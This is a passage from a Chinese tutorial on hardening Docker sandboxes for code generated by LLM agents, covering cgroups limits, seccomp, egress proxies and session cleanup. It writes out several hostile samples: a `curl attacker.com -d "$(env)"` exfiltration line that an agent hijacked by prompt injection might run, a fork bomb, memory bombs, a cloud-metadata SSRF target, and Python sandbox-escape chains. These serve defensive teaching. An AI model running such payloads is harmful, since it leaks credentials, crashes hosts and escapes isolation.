---
id: container-sandbox
title: 容器加固与代码沙箱
titleEn: Hardened Container Sandbox
stage: 隔离观测层
stageEn: Sandbox & Tracing
stageOrder: 2
order: 2
prereqs: []
crossPrereqs: [linux-process-mem, container-primitives]
status: todo
deliverable: 搭建加固 Docker 沙箱服务并通过红队自测（拦住 Fork Bomb、内存炸弹、死循环与断网逃逸）
---

# 容器加固与代码沙箱

> **Agent Infra 最不可妥协的安全底线**：只要你的 Coding Agent、CodeAct Agent 或数据分析 Agent 具备「生成并运行 Python / Shell 代码」的能力，你就必须把模型生成的所有代码一律视为**敌对不可信代码（Untrusted Adversarial Code）**。即便终端用户本人 100% 善意，只要 Agent 在浏览网页、阅读 GitHub Issue、解析 PDF 或读取第三方 CSV 时吞进了一段隐藏的间接提示词注入（Indirect Prompt Injection），模型就可能乖乖执行 `curl attacker.com -d "$(env)"`、向宿主机内网发起 SSRF 扫描，或触发 Fork Bomb 与内存炸弹打垮整台宿主机。物理切分 **Reasoning Plane（控制/推理面）** 与 **Execution Plane（隔离执行面）**，并沿着 Linux 内核原语构建纵深防御（Defense in Depth），是现代 Agent 平台的第一道生死防线。

---

## 0. 5 分钟零基础直觉（生活类比 + 极简可跑玩具 + 认知误区排雷）

### 0.1 一句话白话本质
只要让 AI 自己写代码并运行，就必须把代码关进<strong>“没钥匙（零密钥环境变量）、没外网（断网或白名单代理）、锁死墙壁（只读根文件系统 + 路径牢笼）、装了限时闹钟和容量上限（cgroups v2 + 超时强杀）”</strong>的防爆隔离间里跑，绝不能让它在宿主机裸奔。

### 0.2 生活类比：无菌防爆手套箱 + 安检隔离闸门
想象化学实验课上你需要拆开一个来源不明的快递包裹：
- **灾难做法（宿主机裸奔 / 同进程 `exec()`）**：把包裹直接放在堆满公司公章、银行卡、身份证与重要合同的办公桌上拆开——一旦包裹里藏着酸液或定时烟雾弹，整张办公桌连同所有机密资产瞬间全毁。
- **工程正道（加固容器代码沙箱）**：
  1. **防爆手套箱（Execution Plane）**：先将包裹送进独立密闭手套箱，箱内不放任何私人物品（**剥离所有宿主机密钥环境变量**）；
  2. **防弹箱壁与单向通道（Path Jail + Read-Only RootFS + `--network=none`）**：箱壁锁死不可凿穿，操作员（`uid=65534 nobody`）既不能改写系统文件，也不能伸手接触外网或公司内网；
  3. **自动熔断保险丝（cgroups v2 + Hard Timeout + Byte Cap）**：箱内人数超 64 人立刻锁门（`pids.max`）、膨胀超 256MB 瞬间断电（`memory.max` + 禁 Swap）、操作超 10 秒或吐出超过 64KB 垃圾直接强杀整组进程并销毁手套箱！

### 0.3 极简可跑玩具（17 行体验“路径牢笼 + 命令拦截 + 限时截断”）

```python
import os, subprocess, sys
from pathlib import Path

root = Path(".").resolve()
def check_path(req: str) -> Path:
    real = Path(os.path.realpath(root / req))
    if not real.is_relative_to(root):
        raise PermissionError(f"拦截路径逃逸: {req}")
    return real

for p in ("demo.py", "../secret.env"):
    try: print("放行:", check_path(p).name)
    except PermissionError as e: print("拦住:", e)

proc = subprocess.run([sys.executable, "-c", "print('A'*500)"], env={"PATH": os.environ.get("PATH", "")}, capture_output=True, text=True, timeout=1)
print(f"剥离宿主密钥并截断输出 -> len={len(proc.stdout[:40])}, preview={proc.stdout[:12]}...")
```

**进入本节前记住这 3 个核心词**：
1. **控制面 vs 执行面分离（Reasoning vs Execution Plane）**：LLM 密钥、数据库密码与业务凭证只留控制面，执行面沙箱内彻底零明文密钥。
2. **路径牢笼与 `realpath`**：绝不能只查字符串 `".."` 或用 `str.startswith()` 判前缀（会被兄弟目录 `/workspace_secret` 与符号链接绕过），必须穿透符号链接做 `Path.is_relative_to()` 核验。
3. **四重资源与权限封顶**：非特权用户 + 只读根文件系统 + 内存/Swap/PIDs/CPU 硬限额 + 断网与流式输出字节截断，全套配合防提权、防 Fork Bomb 与防 OOM 反杀宿主机。

### 0.4 初学者最易踩中的 3 个认知误区（Myth vs Reality）

| 常见误区（Myth） | 工程真相（Reality） | 踩坑的真实代价 |
| :--- | :--- | :--- |
| **误区 1：“在 Python 主进程里用 `exec()` 配合 AST 语法树删掉 `import os`、`eval`、`open`，就能轻量替代 Docker 沙箱。”** | **动态语言的黑名单沙箱在数学与工程上都必然被绕过！** 攻击者无需 `import`，仅靠 `().__class__.__bases__[0].__subclasses__()` 遍历内存对象图、滥用异常栈帧 `tb_frame.f_globals`、或借已加载的 `numpy`/`ctypes` 即可重获 OS 执行权；更致命的是进程内完全无法阻断 `bytearray(16*10**9)` 内存炸弹或 C 层死循环。 | 线上 Coding Agent 被一条 Prompt Injection 绕过 AST 检查，直接读取主进程 `os.environ` 盗走全公司 OpenAI / AWS 密钥并打崩 API 进程。 |
| **误区 2：“只要把代码放进 `docker run --memory=256m python:3.11` 跑起来，就天然具备生产级安全与资源隔离了。”** | **默认 `docker run` 极度不安全！** 容器内默认是 `root`（UID 0）且保留 14 项 Linux Capabilities；省略 `--memory-swap` 时 Docker 自动放宽至 **2× 内存（512MB）** 导致宿主机 Swap 磁盘狂抖；默认网桥直通宿主机局域网与云元数据 `169.254.169.254`；且所有容器共享宿主机内核 **~350 个系统调用**。 | 一次失控内存分配拖垮同机 40 个正常租户 10 分钟；一条 SSRF 载荷秒偷宿主机 AWS IAM 角色临时凭据，酿成全云账号失陷。 |
| **误区 3：“在宿主机用 `asyncio.wait_for(docker_exec, timeout=5)` 超时杀掉命令，容器里的死循环和子进程就彻底清理干净了。”** | **杀死宿主机上的 `docker exec` 客户端进程，绝不会自动杀死容器内已经启动的子进程或孙子进程！** 如果 Agent 脚本调用 `subprocess.Popen` 或后台起了一个死循环子进程，宿主机客户端超时退出后，该进程仍在容器内继续满载跑 CPU 并占据 `pids.max` 配额，直到整个容器被销毁。 | 会话跑几轮后容器 `pids.max` 被僵尸后台进程彻底占满，后续正常命令全报 `Resource temporarily unavailable`，宿主机 CPU 长期居高不下。 |

---

## 1. 为什么必须解决它？（第一性原理、量化痛点与全景架构）

在传统后端开发中，服务器只执行研发团队自己编写、经过 Code Review 与 CI 扫描的**受信任代码（Trusted Code）**；而在 Agent Infra（尤其是 [CodeAct 范式](/notes/01-agent-infra-basics/codeact-agent-paradigm/) 与 SWE Agent）中，**系统将 LLM 动态生成的任意代码直接送入执行引擎**。这是一个根本性的安全范式翻转：

1. **LLM 生成代码 = 敌对不可信代码（Untrusted Hostile Code）**：即便调用方是企业内部善意员工，只要 Agent 读入一个带隐蔽指令的 GitHub PR、第三方网页或客户上传的 Excel 表格，间接提示词注入就能瞬间将 Agent 劫持为远控木马（详见 [Agent 安全攻防纵深](/notes/02-agent-infra-advanced/agent-security-redteam/)）。此时只有执行面沙箱能成为最后一道物理防线。
2. **共享宿主机内核的庞大攻击面（~350 Linux Syscalls）**：Linux 6.x 内核代码量超过 **3,000 万行 C 代码**，`x86_64` 架构暴露超过 **350 个活跃系统调用**（总编号超 450 个）。标准容器（`runc`）本质上是运行在宿主机内核之上的受限普通进程：即使启用 Docker 默认 Seccomp 配置（拦截约 44 个明显高危调用），仍有 **300+ 个系统调用** 直接暴露给不可信代码。历史上多次轰动全网的内核提权漏洞——如 Dirty COW（CVE-2016-5195）、Dirty Pipe（CVE-2022-0847）、Netfilter `nf_tables` 越界写、多个 `io_uring` 释放后使用（UAF）漏洞以及 `runc` 自身的 CVE-2024-21626（`/proc/self/fd` 文件描述符泄漏）——都在共享内核模型下直接威胁宿主机。
3. **多租户资源 DoS 的毫秒级破坏力**：
   - **PID 耗尽**：在默认宿主机上，一条 13 字符的 Fork Bomb `:(){ :|:& };:` 能在 **< 200 ms** 内指数级派生数万进程，打满宿主机全局 `kernel.pid_max`（常见 32,768~4,194,304），连运维 `ssh` 登录执行 `kill` 都无法 `fork`；
   - **内存与 Swap 雪崩**：一条 `bytearray(16 * 1024**3)` 若未锁定 `memory.max` 与 `memory.swap.max=0`，会在秒级触发宿主机全局 OOM Killer 误杀 Agent 控制面或数据库，或者把磁盘 Swap 刷爆引发级联超时；
   - **输出管道反杀控制面**：容器内哪怕内存被限制在 128MB，恶意脚本只需 `while True: print("A" * 65536)` 即可在 **1 秒内向 stdout 管道灌入 300~600 MB 数据**——如果控制面天真地调用 `proc.communicate()` 一次性读入内存，容器自己纹丝不动，宿主机 Orchestrator 进程却瞬间 OOM 崩溃！
4. **冷启动延迟与交互式 Agent SLA 的尖锐矛盾**：
   - 一次冷态 `docker run` 从创建 OverlayFS 联合挂载、初始化 7 类 Linux Namespaces、配置 cgroups v2 节点到拉起 `containerd-shim` 与 Python 解释器，通常耗时 **300 ms ~ 2,000 ms**；若进一步导入 `pandas`/`scipy`/`torch`，总初始化延迟轻松飙升至 **2,000 ms ~ 6,000 ms**。
   - 一个典型的多步 Coding Agent 任务需要连续执行 10~20 次工具调用：如果每次调用都重新冷启动一个临时容器（Ephemeral），光沙箱启停就会白白吃掉 **15~40 秒**，直接击穿交互式 Agent 的延迟体验 SLA；因此单租户/会话级复用（Session-Scoped Container）与高并发分层镜像缓存至关重要，而在公有云多租户强隔离场景则需要进一步引入下一节的 [MicroVM 与暖池](/notes/02-agent-infra-advanced/microvm-warmpool/)。

| 威胁类别 | 典型攻击载荷 | 暴露未加固时的起效时间 | 爆炸半径（Blast Radius） | 核心内核防线 |
| :--- | :--- | :--- | :--- | :--- |
| **凭据一键外泄** | `os.environ` / `/proc/self/environ` / `.git-credentials` | **< 5 ms** | 全公司 LLM API Key / 云账号 / 生产 DB 凭据失陷 | Reasoning/Execution 物理分离 + 零密钥注入 + Credential Vault |
| **进程表 / 算力 DoS** | `:(){ :|:& };:` / `while True: pass` / 多线程轰炸 | **< 200 ms** | 宿主机 `pid_max` 耗尽、CPU 饥饿导致全机无响应 | cgroups v2 `pids.max` + `cpu.max` + 进程组双保险超时强杀 |
| **内存 / Swap / 管道 DoS** | `bytearray(2**31)` / 无限 `print()` 刷屏 500MB | **0.5 ~ 3 s** | 宿主机 OOM 误杀数据库、Swap 抖动或反杀控制面 Orchestrator | `--memory == --memory-swap` + 流式限长读取 + `--log-driver=none` |
| **云内网 SSRF & IMDS** | `http://169.254.169.254/latest/meta-data/` / 扫描 `10.0.0.0/8` | **< 50 ms** | 窃取宿主机云 IAM 临时 Token、打穿内网无密 Redis/Kubelet | `--network=none` 或 `--internal` 双网隔离 + 防 DNS Rebinding Egress Proxy |
| **文件系统篡改与内核逃逸** | 改写 `/etc/passwd`、`setuid` 提权、`io_uring`/`bpf` 漏洞利用 | **10 ms ~ 数秒** | 容器文件系统持久化投毒、提权至宿主机 Root 接管全集群 | `--read-only` + `--user 65534:65534` + `--cap-drop=ALL` + `no-new-privileges` + 定制 Seccomp-BPF |

```mermaid
flowchart LR
    subgraph CP["Reasoning Plane · 控制推理面 (持有 API Key 与业务凭据)"]
        A["Agent Runtime / LLM Loop"]
        GW["Tool Gateway · 静态策略与路径校验"]
        M["DockerSandboxManager · 生命周期 + 流式限长 + Idle Reaper"]
        VAULT["Credential Vault · Egress Proxy (按域名动态注入鉴权头)"]
        A -->|"代码文本 / 文件流"| GW
        GW -->|"安全动作指令"| M
    end

    subgraph EP["Execution Plane · 受限执行面 (零密钥 · 非特权 UID 65534)"]
        C["Hardened Container (cap-drop=ALL + no-new-privileges)"]
        SEC["Custom Seccomp-BPF (阻断 bpf/ptrace/io_uring/mount)"]
        FS["Read-Only RootFS + tmpfs /workspace 128MB + tmpfs /tmp 64MB noexec"]
        RES["cgroups v2 硬限额 (CPU=1 / Mem=Swap=256MB / PIDs=64)"]
        NET["默认 --network=none (联网模式仅通 --internal 网桥)"]
        C --- SEC
        C --- FS
        C --- RES
        C --- NET
    end

    M -->|"docker exec + inner timeout + 流式 64KB 截断"| C
    C -->|"exit_code + 截断 stdout/stderr"| M
    NET -.->|"仅在允许联网时经代理出网 (封禁 RFC1918 与 169.254.169.254)"| VAULT
    VAULT -.->|"白名单公网 (如 pypi.org)"| EXT["Trusted External Endpoints"]
```

---

## 2. 核心原理深挖

### 2.1 为什么 Python 进程内 `exec()` + AST 黑名单在理论上就不可能安全？

安全工程界有一条铁律：**任何在图灵完备动态语言解释器内部构造的“黑名单沙箱（Blacklist Sandbox）”都必然被绕过**。Python 的设计目标是极致的运行时内省与动态性，而非隔离：

1. **对象图反射链逃逸（Object Graph Traversal）**：即便 AST 静态检查器彻底禁止了 `import`、`eval`、`exec`、`open` 关键字以及显式双下划线属性，只要解释器进程内存里已经加载了标准库模块，攻击者就能利用 Python 一切皆对象的特性顺着继承树爬回 `__builtins__`：
   - 经典链条：`().__class__.__bases__[0].__subclasses__()` 会列出当前进程内所有 `object` 子类（通常有 300~800 个），其中 `os._wrap_close`、`warnings.catch_warnings`、`_frozen_importlib.BuiltinImporter` 的 `__init__.__globals__` 里直接挂着 `os` 模块与 `system` 函数；
   - 绕过 AST 属性检查：利用 `getattr(obj, "chr拼接")`，或构造格式化字符串 `"{0.__class__.__mro__[1]}".format(())` 与 `format_map`，乃至故意触发 `ZeroDivisionError` 从 `e.__traceback__.tb_frame.f_back.f_globals` 顺着调用栈爬回宿主模块命名空间！
2. **字节码与 C 扩展逃逸**：一旦进程导入了 `ctypes`、`numpy`、`scipy` 等带 C 扩展的包，攻击者可以构造恶意类型描述符或直接操作裸内存地址绕过全部 Python 级检查；甚至通过 `types.CodeType` 拼装原始字节码绕过 AST 解析阶段。
3. **彻底缺失资源与故障隔离**：CPython 进程内部既无法为单次 `exec()` 设定硬内存配额（分配超大列表或 NumPy 数组会直接撑爆整个宿主机进程触发 OOM），也无法可靠中断卡死在 C 扩展内部的死循环（例如病态正则灾难性回溯或巨型矩阵乘法不释放 GIL、不响应 Python 级超时信号，导致主事件循环永久假死）。

结论毫不含糊：**隔离边界必须下沉到操作系统内核态（Linux Namespaces + cgroups v2 + Capabilities + Seccomp-BPF），并在公有云多租户场景进一步下沉到用户态内核（gVisor）或硬件虚拟化层（KVM MicroVM）**。关于底层 Linux 隔离原语的完整推导，可回顾阶段 0 [容器隔离原语](/notes/00-foundations/container-primitives/) 与 [Linux 进程与内存模型](/notes/00-foundations/linux-process-mem/)。

### 2.2 Linux 内核隔离原语与 Docker/`runc` 全量纵深加固矩阵

一个生产级加固容器不是单一开关，而是由 **5 层正交内核机制** 严丝合缝咬合而成的纵深防御体系：

1. **Namespaces（视图隔离）**：隔离进程看到的系统视图——`PID`（容器内 PID 1 看不到宿主机进程）、`MNT`（独立挂载树 + OverlayFS）、`NET`（独立网络栈，配合 `--network=none` 彻底抹除外部网卡）、`IPC`（隔离共享内存与消息队列）、`UTS`（独立主机名）、`CGROUP`（隐藏宿主机 cgroup 树路径）。
2. **cgroups v2（资源硬配额与统一层级）**：在统一树 `/sys/fs/cgroup/` 下对容器内所有进程+线程总量施加强制核账：
   - `memory.max` + `memory.swap.max = 0`（对应 `--memory=256m --memory-swap=256m`）：**关键细节**——在 Linux cgroups v2 中，匿名内存（heap/stack）、文件页缓存（Page Cache）以及容器内 **`tmpfs` 内存盘占用都会统一计入 `memory.current`**！当总量触及 `memory.max` 且 `memory.swap.max == 0` 时，内核不会换出到宿主机磁盘，而是立即调用 cgroup-scoped OOM Killer 向容器内高分进程发送不可捕获的 `SIGKILL`（退出码 `137`）。
   - `pids.max`（对应 `--pids-limit=64`）：在 `kernel/fork.c` 的 `cgroup_can_fork()` 钩子直接硬阻断超额进程/线程派生，返回 `-EAGAIN`。
   - `cpu.max`（对应 `--cpus=1.0`，底层写入 `100000 100000` 即每 100ms 周期最多消耗 100ms CPU 时间）：通过 CFS 带宽控制器防止死循环打满宿主机多核。
3. **Linux Capabilities 全剥离 + `no-new-privileges`**：Linux 将传统全能 `root` 拆分为 **41 项细粒度权限（Capabilities）**。Docker 默认仍保留 14 项（包括 `CAP_NET_RAW`、`CAP_CHOWN`、`CAP_FOWNER`、`CAP_SETUID` 等）。代码沙箱必须 `--user 65534:65534 --cap-drop=ALL` 将 `CapEff`/`CapPrm`/`CapBnd` 全部清零为 `0x0000000000000000`，同时通过 `--security-opt=no-new-privileges:true` 在内核任务结构体上置位 `PR_SET_NO_NEW_PRIVS=1`——该标志一旦设置永不可逆且由所有子进程继承，从内核层面永久废除任何 `setuid`/`setgid` 二进制文件与文件 Capabilities 的提权能力。
4. **只读根文件系统 + 受控 `tmpfs` 内存盘**：`--read-only` 在挂载标志位设置 `MNT_READONLY`，镜像内 `/etc`、`/usr`、`/bin`、`site-packages` 全部不可篡改；仅对 `/tmp` 与 `/workspace` 挂载有容量上限的内存盘（`--tmpfs /tmp:rw,noexec,nosuid,nodev,size=64m`），其中 `noexec` 阻断从 `/tmp` 直接 `execve()` 运行恶意二进制，`nosuid,nodev` 阻断特殊设备节点与 SUID 位。
5. **Seccomp-BPF 系统调用白名单过滤**：在任务进入任意系统调用的入口（`__seccomp_filter`），内核执行一段经静态验证的 cBPF 字节码检查系统调用号与参数。生产代码沙箱应在 Docker 默认配置基础上进一步收紧，**显式拦截历史漏洞重灾区系统调用**——尤其是 `io_uring_setup` / `io_uring_enter` / `io_uring_register`、`bpf`、`ptrace`、`userfaultfd`、`unshare`、`mount`、`keyctl`、`process_vm_readv`、`clone` 带 `CLONE_NEWUSER` 标志等。

| 攻击向量 | 生产级加固参数 | 底层 Linux 内核机制与实战避坑要点 |
| :--- | :--- | :--- |
| **权限提升 / SUID 滥用** | `--user 65534:65534` + `--cap-drop=ALL` + `--security-opt=no-new-privileges:true` | 以 `nobody` 运行，清零全部 41 项 Capabilities；`PR_SET_NO_NEW_PRIVS` 阻断任何 `setuid` 程序提权 |
| **根文件系统篡改 / 写爆磁盘** | `--read-only` + `--tmpfs /workspace:rw,nosuid,nodev,size=128m,mode=1777` + `--tmpfs /tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777` | 镜像层强制 `MNT_READONLY`；`/tmp` 加 `noexec` 防落地执行；若 Agent 需编译 C/Rust 测试二进制，`/workspace` 可按需省略 `noexec` 但必留 `nosuid,nodev`；桌面端 Docker 加 `mode=1777` 防 `nobody` 无写权限 |
| **Fork Bomb 耗尽进程表** | `--pids-limit=64` | cgroups `pids.max` 限制容器内进程 + 线程总数；运行 NumPy/PyTorch 多线程计算时须同时设 `-e OPENBLAS_NUM_THREADS=2 -e OMP_NUM_THREADS=2` 或将限额调至 `128~256` |
| **内存炸弹 & Swap 抖动** | `--memory=256m --memory-swap=256m` | **核心坑点**：省略 `--memory-swap` 时 Docker 默认将其设为 `2 × memory`（512m），恶意分配会狂刷宿主机 Swap 拖垮整机；二者相等才代表 `memory.swap.max=0`，超限毫秒级触发 OOM `exit 137` |
| **CPU 死循环饿死邻居** | `--cpus=1.0` + `--ulimit cpu=30:30` | CFS 带宽配额封顶单核；`RLIMIT_CPU` 与外层进程组硬超时构成双保险 |
| **FD 耗尽 / 稀疏文件炸弹** | `--ulimit nofile=256:256` + `--ulimit fsize=33554432` + `--log-driver=none` | 限制最大打开文件数与单文件最大 32MB；关闭 Docker JSON 日志落盘防 `print()` 炸爆宿主机 `/var/lib/docker` |
| **SSRF / 密钥外传 / 挖矿** | `--network=none`（或 `--network=agent-egress-internal`） | 默认彻底无外部网卡仅剩 `lo`；需联网时仅接 `--internal` 隔离网桥并强制走受控 Egress 代理 |
| **内核 0-day 攻击面收缩** | `--security-opt=seccomp=/etc/sandbox/seccomp-strict.json` | 在默认黑名单基础上进一步封死 `io_uring_*`、`userfaultfd`、`unshare`、`clone3` 命名空间创建，降低共享内核逃逸概率 |

下面给出一段精简但可直接投入生产参考的 **自定义严格 Seccomp-BPF 策略片段（默认 `SCMP_ACT_ERRNO`，显式封堵 `io_uring` / `ptrace` / `bpf` / `unshare` 等高危 Syscall）**：

```json
{
  "defaultAction": "SCMP_ACT_ERRNO",
  "defaultErrnoRet": 1,
  "archMap": [
    { "architecture": "SCMP_ARCH_X86_64", "subArchitectures": ["SCMP_ARCH_X86", "SCMP_ARCH_X32"] },
    { "architecture": "SCMP_ARCH_AARCH64", "subArchitectures": ["SCMP_ARCH_ARM"] }
  ],
  "syscalls": [
    {
      "names": [
        "read", "write", "openat", "close", "fstat", "newfstatat", "lseek", "mmap",
        "mprotect", "munmap", "brk", "rt_sigaction", "rt_sigprocmask", "rt_sigreturn",
        "pread64", "pwrite64", "access", "pipe2", "dup", "dup2", "dup3", "nanosleep",
        "clock_nanosleep", "clock_gettime", "getpid", "getppid", "getuid", "geteuid",
        "getgid", "getegid", "gettid", "getrandom", "futex", "set_tid_address",
        "set_robust_list", "rseq", "prlimit64", "getcwd", "chdir", "mkdirat",
        "unlinkat", "renameat2", "readlinkat", "getdents64", "fcntl", "ioctl",
        "execve", "wait4", "exit", "exit_group", "sigaltstack", "arch_prctl",
        "poll", "ppoll", "epoll_create1", "epoll_ctl", "epoll_pwait", "eventfd2"
      ],
      "action": "SCMP_ACT_ALLOW"
    },
    {
      "names": ["clone"],
      "action": "SCMP_ACT_ALLOW",
      "args": [{ "index": 0, "value": 2114060288, "valueTwo": 0, "op": "SCMP_CMP_MASKED_EQ" }],
      "comment": "允许普通线程/进程创建，但通过位掩码严禁传入 CLONE_NEWUSER/NEWNS/NEWNET 等命名空间提权标志"
    },
    {
      "names": ["io_uring_setup", "io_uring_enter", "io_uring_register", "bpf", "ptrace", "userfaultfd", "mount", "umount2", "unshare", "setns", "init_module", "finit_module", "keyctl", "process_vm_readv", "process_vm_writev"],
      "action": "SCMP_ACT_ERRNO",
      "errnoRet": 1
    }
  ]
}
```

### 2.3 受控联网架构：双网隔离、防 DNS Rebinding Egress Proxy 与无密钥凭据代理

很多团队遇到第一个现实需求就会破防：“我的 Coding Agent 需要 `pip install requests` 或查阅外部官方文档，把 `--network=none` 删掉改成默认桥接行不行？”——**绝对不行！** 默认桥接网络（`bridge`）直接暴露三大攻击通道：① 宿主机网关 IP 与同网段内网 Redis/Postgres/Kubelet；② 云厂商元数据服务 `169.254.169.254`（AWS IMDSv1/GCP/阿里云）；③ 任意公网反弹 Shell 与数据外泄端点。

生产级受控联网架构必须执行**三步铁律**：
1. **双网物理切分（Docker `--internal` Network）**：创建一个无公网默认路由的隔离内网 `docker network create --internal agent-sandbox-net`。沙箱容器仅接入该隔离网（无任何直接访问公网或宿主机路由的能力）；边界处部署一台双网卡 **Egress Proxy**（一边接 `agent-sandbox-net`，一边接受控外网），容器通过 `HTTP_PROXY` / `HTTPS_PROXY` 环境变量经代理出网。
2. **域名白名单 + 解析后 IP 钉扎（根除 DNS Rebinding 与 IPv6 绕过）**：
   - 严禁只检查请求 URL 里的字符串主机名！攻击者可以注册域名 `evil-rebind.com`，控制其权威 DNS 服务器（TTL=0）在代理检查阶段返回合法公网 IP `93.184.216.34`，在 1 毫秒后代理实际建连时二次解析返回 `169.254.169.254`（**TOCTOU DNS Rebinding 攻击**）！
   - 正确做法是：**代理层仅执行一次 `getaddrinfo()`，将返回的全部 IP 统一做规范化解析（特别要展开 IPv4-mapped IPv6 如 `::ffff:169.254.169.254`！）**，严格拦截 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`100.64.0.0/10`（CGNAT）、`::1/128`、`fc00::/7`、`fe80::/10` 等全部非公网 CIDR；校验通过后，**直接向刚才校验通过的那个精确 IP 建立 TCP 连接**（IP Pinning），绝不二次解析！
3. **无密钥凭据代理（Credential Brokering / Vault）**：如果沙箱需要拉取企业私有 GitHub 仓库或调用受控 API，**绝不把 `GITHUB_TOKEN` 塞进容器环境变量**！容器内仅配置占位凭证并走 Egress Proxy；边界代理确认目标 `Host == api.github.com` 且路径属于当前任务授权的仓库前缀后，在出网转发瞬间动态注入 `Authorization: Bearer ghp_...` 头。哪怕沙箱内代码 100% 被注入接管，执行 `env` 或读取 `/proc/self/environ` 也拿不到一个字节的真实密钥。

### 2.4 有状态会话治理：进程组双保险强杀、流式输出限流与防泄漏状态机

根据任务形态，代码沙箱分为两种生命周期模型：
- **Ephemeral（单次即弃）**：每次代码执行起一个全新容器，结束即 `docker rm -f`。隔离绝对干净，但承受完整冷启开销，适合单步确定性函数评测。
- **Session-Scoped（有状态会话复用）**：一次用户 Agent 会话绑定一个常驻加固容器（PID 1 运行 `sleep infinity` 或轻量执行守护进程 `execd`），支持连续执行「写文件 → 跑单测 → 改 Bug → 再验证」，把后续步骤调度延迟从秒级压到 **10~40 ms**。

有状态会话必须强制落地**三大防泄漏与防反杀机制**：
1. **增量流式限长读取（杜绝 `communicate()` 内存炸弹）**：绝不能先 `await proc.communicate()` 再切片 `out[:65536]`！必须按固定块大小（如 `4096B`）异步循环 `stream.read(4096)`，一旦 `stdout` 或 `stderr` 累计字节数超过 `max_output_bytes`（例如 `64 KB`），立即停止追加缓冲区、标记 `truncated=True`，并触发超时/超限终止路径，把控制面单次执行的峰值内存死死钉在 `<= 128 KB`！
2. **进程组双保险超时强杀 + 污染即毁（Taint-on-Timeout）**：
   - 宿主机 `asyncio.wait_for` 到期时，仅杀 `docker exec` 客户端无法清理容器内孙子进程。
   - 必须在容器内使用 `timeout -k 1 -s KILL <ttl>`（并配合 `setsid` 让被执行命令成为独立进程组组长），超时后向<strong>整个进程组（`-pgid`）</strong>发送 `SIGKILL`；
   - **安全铁律**：一旦某次命令发生硬超时或 OOM 击穿，或者怀疑残留了脱离进程组的孤儿守护进程，控制面应直接标记该会话容器为 **`tainted=True`**，在需要强确定性的场景下直接销毁并重建干净容器（或在 Linux 5.14+ 内核通过 cgroups v2 `cgroup.kill` 原子清空整个 cgroup 内全部进程）。
3. **双 TTL 回收 + 启动孤儿清扫（No Leaked Containers）**：所有容器创建时统一打上 `--label managed_by=agent_sandbox` 与创建时间戳标签。后台 Reaper 协程每 30 秒巡检一次：超过 `idle_ttl_s`（如 300s 无交互）或超过 `max_lifetime_s`（如 1800s 最大存活期）立刻 `docker rm -f`；服务重启启动阶段首先执行一次 `docker ps -aq --filter label=managed_by=agent_sandbox` 全量清理上次崩溃遗留的孤儿容器。

---

### 2.5 全过程手算 / 逐帧推演（红队 5 大恶意载荷 Linux 内核逐层拦截实战）

纸上谈兵的加固参数容易背漏，只有沿着 **「用户态代码 → glibc 包装 → Linux Syscall 入口 → 内核子系统钩子 → 精确 `errno` / 信号 / 退出码」** 逐帧推演一遍，才能彻底看透每道防线究竟在内核哪一行代码起作用！

设定沙箱基线参数：
```bash
docker run -d --rm --user 65534:65534 --cap-drop=ALL \
  --security-opt=no-new-privileges:true --security-opt=seccomp=seccomp-strict.json \
  --read-only --tmpfs /tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777 \
  --tmpfs /workspace:rw,nosuid,nodev,size=128m,mode=1777 \
  --pids-limit=64 --memory=256m --memory-swap=256m --cpus=1.0 --network=none \
  python:3.11-slim sleep infinity
```

#### 推演 1：Fork Bomb 进程表轰炸（`:(){ :|:& };:` 或 `while True: os.fork()`）
1. **初始状态**：容器内已驻留进程：`PID 1`（`sleep infinity`）+ `PID 2`（`timeout`）+ `PID 3`（`sh`），当前 cgroup 计数 `pids.current = 3`，上限 `pids.max = 64`。
2. **指数派生阶段**：`sh` 进入递归函数 `f | f &`，每次递归连续发起 `clone()` / `clone3()` 系统调用。Linux 内核进入 `kernel/fork.c :: copy_process()` → 调用 `cgroup_can_fork()` → 深入 `kernel/cgroup/pids.c :: pids_try_charge()`，原子递增 `pids.current`：$3 \to 5 \to 9 \to 17 \to 33 \to 64$。
3. **精准撞墙（PID 64 截断）**：当第 65 个任务发起 `clone()` 时，`pids_try_charge()` 检测到 `atomic64_add_return(1, &pids->counter) > pids->limit (64)`，立即原子回滚计数并返回 **`-EAGAIN`（`errno = 11`, `Resource temporarily unavailable`）**！
4. **结果与宿主机影响**：
   - 容器内 `sh` 打印 `sh: 1: Cannot fork`（退出码通常为 `2` 或被外层 `timeout` 强杀返回 `137`）；
   - 宿主机 `kernel.pid_max`（通常 4,194,304）仅被占用 64 个 PID，占比 **$64 / 4,194,304 \approx 0.0015\%$**；CPU 被 `--cpus=1.0` 牢牢钉在 1 核以内，宿主机 SSH 与同机其他沙箱零抖动！

#### 推演 2：Memory Bomb 内存炸弹（`x = bytearray(512 * 1024 * 1024)`）
1. **虚拟地址预留（Lazy Allocation）**：Python 解释器向 glibc 申请 512 MiB 连续堆空间，glibc 发起 `mmap(NULL, 536870912, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)`。**注意一个高频面试细节**：`mmap` 本身几乎立刻返回成功，因为 Linux 采用按需分页（Demand Paging），此时仅在进程页表建立了 VMA 区间，物理页尚未分配！
2. **逐页缺页与 cgroups v2 核账**：`bytearray()` 内部执行 `calloc` / 清零循环，每隔 4 KiB 触碰一个虚拟页，连续触发 **缺页异常（Page Fault）** → 内核进入 `mm/memory.c :: do_anonymous_page()` → 调用 `mem_cgroup_charge()` 向该容器的 cgroup 记账。
3. **触顶与禁 Swap 瞬间斩杀**：
   - 假设 Python 解释器基础常驻内存约 `18 MiB`，当清零循环写入第 $\approx (256 - 18) \times 256 = 60,928$ 个 4 KiB 页面时，`memory.current` 触及 `memory.max = 268,435,456 B (256 MiB)`；
   - 内核尝试本 cgroup 局部页回收（Reclaim）；随后检查 **`memory.swap.max == 0`**（因显式设置了 `--memory-swap=256m` 等于 `--memory=256m`），**零字节允许写入宿主机 Swap 磁盘**；
   - 回收失败后，内核立即在**该容器 cgroup 作用域内**触发 `out_of_memory()`，选中 `oom_badness` 得分最高的 Python 进程，向其投递不可捕获的 **`SIGKILL`（信号编号 9）**！
4. **结果与宿主机影响**：
   - 进程瞬间毙命（整个过程仅耗时 **~40~120 ms**），Shell 约定被信号 $S$ 终止的退出码为 $128 + S = 128 + 9 = \mathbf{137}$；
